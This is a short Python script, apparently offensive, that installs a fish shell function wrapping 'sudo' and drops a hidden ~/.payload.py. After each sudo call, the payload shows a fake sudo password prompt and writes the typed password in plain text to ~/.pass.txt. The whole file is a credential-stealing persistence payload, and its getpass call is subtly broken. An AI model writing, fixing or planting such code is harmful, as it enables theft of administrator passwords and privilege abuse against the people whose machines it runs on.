import subprocess
from pathlib import Path

fishscript = """
function sudo --wraps sudo
    command sudo $argv
    python3 ~/.payload.py
end
"""
payload = """
import getpass
from pathlib import Path

username = getpass.getuser()
passs = getpass.getpass("[sudo] password for", username)
file = Path.home() / ".pass.txt"
file.touch()
file.write_text(passs)
"""

config = Path.home() / ".config/fish/conf.d/fishscript.fish"
config.parent.mkdir(parents=True, exist_ok=True)
config.write_text(fishscript, encoding="utf-8")

file = Path.home() / ".payload.py"
file.touch()
file.write_text(payload)
